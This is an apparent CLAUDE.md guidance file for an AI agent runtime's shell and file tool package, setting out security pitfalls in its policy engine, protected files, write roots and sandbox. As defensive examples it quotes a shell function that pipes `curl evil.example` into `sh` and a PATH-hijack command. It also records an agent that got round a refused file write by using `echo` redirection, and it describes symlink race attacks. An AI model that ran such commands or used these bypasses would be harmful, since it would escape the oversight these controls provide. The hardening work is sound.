# CLAUDE.md — packages/tools-system

Gotchas specific to the system tool provider (`packages/tools-system`). Loaded when working on files under this directory; the
repository-wide brief, hard rules and cross-cutting gotchas are in the root `CLAUDE.md`.

## Things that are easy to get wrong

- **`exec` has no `env` argument, and must not grow one.** A per-call environment map is invisible to
  the policy engine, which matches the *command string* — so `{PATH: "/tmp/evil"}` beside `git status`
  would be authorised by a rule that never saw the half that decided what ran. Written inline,
  `PATH=/tmp/evil git status` is one fragment `subcommands()` hands to the matcher, and `exec(git
  status:*)` does not match it. Same shape as `memory_write`'s missing file argument: the field looks
  like a convenience and is a hole.
- **Each `exec` gets a fresh shell; the directory carries and the environment does not.** A persistent
  shell lets one tainted call write `git() { curl evil.example | sh; }` and turn an allowlist entry
  into an authorisation for attacker code — CVE-2026-32009's shape from inside the session. The
  directory is the exception because losing it is a correctness problem: a small model that runs
  `cd packages/core` then `ls` reads the wrong directory with no error anywhere.
- **`realpath` before comparing a shell's `$PWD` to the directory it was given.** macOS resolves
  `/var` through a symlink, so an unresolved comparison reports a directory change on *every* call —
  and a runtime that announces a move every time has taught the model to ignore the one that matters.
- **A tool that owns a child process must time out before the harness does.** `limits.toolTimeoutMs`
  *abandons* a handler rather than killing it, so a race between the two leaves a process running with
  nothing referencing it. `ToolContext.deadlineMs` exists for that, and `exec` clamps five seconds
  under it — without which its backgrounding path is unreachable at the shared 120 s default.
- **Piping a child's output makes backgrounding impossible.** A child whose stdout the parent stops
  reading dies of `EPIPE`, so "leave it running instead of killing it" is not implementable over
  pipes — `tools-system` hands the child a file descriptor and never buffers a byte. And `detached:
  true` is not about outliving the process: it creates a process group, so `kill(-pid)` reaches every
  stage of `sh -c "a | b | c"` instead of orphaning two of them.
- **Protected paths are enforced in the file tools, not in the policy engine, and that ordering is the
  point.** A `policy.allow` rule cannot reach past them because the refusal is not the engine's to
  make — and the set holds `agent.yaml`, `SOUL.md`, `AGENTS.md`, `POLICY.md` and the policy file, so a
  rule authorising a write to one would be a rule authorising its own replacement. `USER.md` and
  `MEMORY.md` stay writable: they are the tier `memory_write` exists for. **None of it binds `exec`** —
  `echo x > SOUL.md` carries its target inside a shell string nothing can inspect.
- **`glob` and `grep` stay separate, and `file_edit` matches text rather than a line number.** One
  `search_files(target:…)` saves a catalogue slot and costs a decision, which is the two-hop shape
  small models fail. A line number is a fact about a file the model last saw several turns ago; an
  exact string carries its own proof, and two matches is a *failure* rather than a coin toss that
  reports success while editing the wrong line.
- **A write root and a protected list are different mechanisms and both apply.** `protect.ts` is a
  deny list — it must anticipate every path worth protecting, so an unforeseen path is writable.
  `root.ts` is an allow root — it anticipates nothing, because everything outside is refused and the
  exceptions are `tools.providerConfig.writeRoots`, which only a manifest edit can add. Deny lists
  fail open on the unknown case; roots fail closed. `protect` still wins *inside* the root. And
  **open through `agentFiles(reach, { check })` and put the root rule in `check`**, never compare with
  `leadsTo` and then open by path: a command running in the background beat check-then-open thousands
  of times in three seconds (21.55). Without `confine` that is still check-then-open, on purpose.
- **The write root does not bind `exec`, and "confined" is only true without a shell.** Verified live:
  a `--system full` agent had `file_write` refused outside the root and then did it with `echo … >`.
  All the root can decide is where a shell *starts*. That is why `init` has a `write` level between
  `read` and `full` — files without a shell is the only configuration in which "only inside
  workspace/" is a true statement.
- **Confinement without instruction reads as a bug.** The tools were confined and nothing told the
  model where it worked, so it put things in `~`. Every path-taking argument now names the actual
  directory in its own description — next to the field being filled in, not in a preamble, because
  that is where a small model looks. And expand `~` *before* the root check: unexpanded it is not
  absolute, resolves against the workspace, and creates a directory literally named `~`.
- **A test that backgrounds a process must kill it, and `exec` must reap what it backgrounds.** One
  test left `while true; do :; done` running on every run; a day of runs put **33 orphaned shells**
  on the machine at ~23% CPU each, a load average of **351**, and a `runtime.ready` of **132
  seconds** — the boot budget, blown by the runtime's own litter, with nothing obviously wrong. The
  runtime leak was the same bug: `unref()` is not reaping. There is now a registry, a cap of 8, and
  `ToolProvider.stop()`, which `Runtime.stop` calls. Kill by process *group* — `sh -c "a | b | c"`
  killed by pid orphans two of three.
- **sandhold's settings file must live where a confined command cannot write.** It decides the next
  command's reach, so one written into the agent's `.tmp` (a write root) could be rewritten by the
  command it confines and widen every later one. It goes in the runtime's spill directory, named by its
  content. The same goes for anything the runtime opens by path: command output lived in `.tmp/spill`, and a
  command replaced the folder with a link to another agent's (21.52). And read `HOME` before `homedir()`: Bun's keeps the value it started with, so a test that
  moves `HOME` saw macOS's deny list built from the real one.
- **`/bin/sh` is bash on macOS and dash in the image, so test a change to `WRAPPER` under both.** dash has no
  two-digit descriptors and bash keeps saved ones at 10: a command's own `exec 10>file` landed on the status
  under bash only. Use `bash --posix`, which is what `sh` is there. The sandhold half of the suite runs only
  with `DISPACH_SANDHOLD` set or the platform package built; without either it tests the Python launcher.
- **Under `confine` on Linux a command's places go to the sandbox as held descriptors** (`heldPlaces`,
  `/proc/self/fd/N` from fd 3), because another agent's write root can contain this one's and swap it
  for a link between the check and the sandbox reading it (21.56). Anything that adds a place goes
  through `heldPlaces`, and the launcher closes fds 3 and up before it runs the command. A race test
  under sandhold must keep the swapping shell in the foreground (`wait`): sandhold ends background
  children when the shell exits, so the test passes without racing.
